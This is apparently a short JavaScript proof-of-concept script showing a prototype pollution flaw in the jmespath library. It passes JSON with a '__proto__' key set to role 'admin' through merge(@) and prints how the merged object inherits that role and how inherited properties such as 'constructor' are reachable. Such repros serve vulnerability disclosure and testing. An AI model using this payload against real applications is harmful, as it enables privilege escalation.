import { createRequire } from "node:module";

const require = createRequire(new URL("../lib-repro/package.json", import.meta.url));
const jmespath = require("jmespath");

const input = JSON.parse('{"__proto__":{"role":"admin"},"name":"u"}');
const merged = jmespath.search(input, "merge(@)");
console.log("input own keys        =>", JSON.stringify(Object.keys(input)));
console.log("input role            =>", jmespath.search(input, "role"));
console.log("merged own keys       =>", JSON.stringify(Object.keys(merged)));
console.log("merged role           =>", jmespath.search(input, "merge(@).role"));
console.log("merged prototype role =>", Object.getPrototypeOf(merged).role);
console.log("constructor lookup    =>", typeof jmespath.search({}, "constructor"));
console.log("constructor name      =>", jmespath.search({}, "constructor").name);
